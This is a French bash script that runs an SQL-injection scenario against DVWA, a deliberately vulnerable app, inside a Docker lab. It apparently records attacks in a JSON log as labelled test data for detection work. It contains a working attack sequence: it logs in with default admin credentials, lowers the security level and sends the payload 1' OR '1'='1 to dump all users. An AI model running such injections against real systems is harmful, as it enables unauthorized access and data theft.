#!/bin/bash
# Scenario 3 : injection SQL sur DVWA depuis l'attaquant.
# Reproduit l'attaque "1' OR '1'='1" qui extrait tous les utilisateurs.
# Enregistre l'attaque dans donnees_test/attaques.json (format commun).

# --- Parametres ---
CIBLE="dvwa"
ATTAQUANT="attaquant"
COMPOSE="infra/docker-compose.yml"
FICHIER_ATTAQUES="donnees_test/attaques.json"

# --- Recuperer les IP automatiquement ---
IP_ATTAQUANT=$(docker inspect -f '{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}' "$ATTAQUANT")
IP_CIBLE=$(docker inspect -f '{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}' "$CIBLE")

# --- Horodatage de debut (UTC) ---
DEBUT=$(date -u +"%Y-%m-%dT%H:%M:%S.%3NZ")
ID_ATTAQUE="ATK-$(date -u +"%Y%m%d-%H%M%S")"

echo "=================================================="
echo "Scenario    : injection SQL (DVWA)"
echo "ID attaque  : $ID_ATTAQUE"
echo "Attaquant   : $IP_ATTAQUANT"
echo "Cible       : $CIBLE ($IP_CIBLE)"
echo "Debut (UTC) : $DEBUT"
echo "=================================================="

# --- Lancer l'injection SQL depuis l'attaquant ---
# Sequence : creer la base DVWA (setup) -> se connecter -> injecter.
docker compose -f "$COMPOSE" exec -T "$ATTAQUANT" sh -c '
  rm -f /tmp/c.txt
  # 1. Setup : creer/reinitialiser la base (DVWA la vide a chaque redemarrage)
  TS=$(curl -s -c /tmp/c.txt http://dvwa/setup.php | grep -o "[a-f0-9]\{32\}" | head -1)
  curl -s -b /tmp/c.txt -c /tmp/c.txt -d "create_db=Create+%2F+Reset+Database&user_token=$TS" http://dvwa/setup.php -o /dev/null
  # 2. Login admin/password
  TL=$(curl -s -c /tmp/c.txt http://dvwa/login.php | grep -o "[a-f0-9]\{32\}" | head -1)
  curl -s -b /tmp/c.txt -c /tmp/c.txt -d "username=admin&password=password&Login=Login&user_token=$TL" http://dvwa/login.php -o /dev/null
  sleep 2
  echo "security	low" >> /tmp/c.txt
  # 3. Injection SQL : 1 OR 1=1 -> extrait tous les utilisateurs
    curl -s -b /tmp/c.txt "http://dvwa/vulnerabilities/sqli/?id=1%27+OR+%271%27%3D%271&Submit=Submit" | grep -o "First name" | wc -l
'

# --- Horodatage de fin (UTC) ---
FIN=$(date -u +"%Y-%m-%dT%H:%M:%S.%3NZ")
echo "=================================================="
echo "Fin (UTC)   : $FIN"
echo "=================================================="

# --- Enregistrer l'attaque dans le fichier JSON ---
jq --arg id "$ID_ATTAQUE" \
   --arg sc "injection_sql" \
   --arg outil "curl" \
   --arg src "$IP_ATTAQUANT" \
   --arg dst "$IP_CIBLE" \
   --arg deb "$DEBUT" \
   --arg fin "$FIN" \
   '. += [{id_attaque:$id, scenario:$sc, outil:$outil, ip_source:$src, ip_cible:$dst, debut:$deb, fin:$fin}]' \
   "$FICHIER_ATTAQUES" > /tmp/attaques.tmp && mv /tmp/attaques.tmp "$FICHIER_ATTAQUES"

echo "Attaque enregistree dans $FICHIER_ATTAQUES"
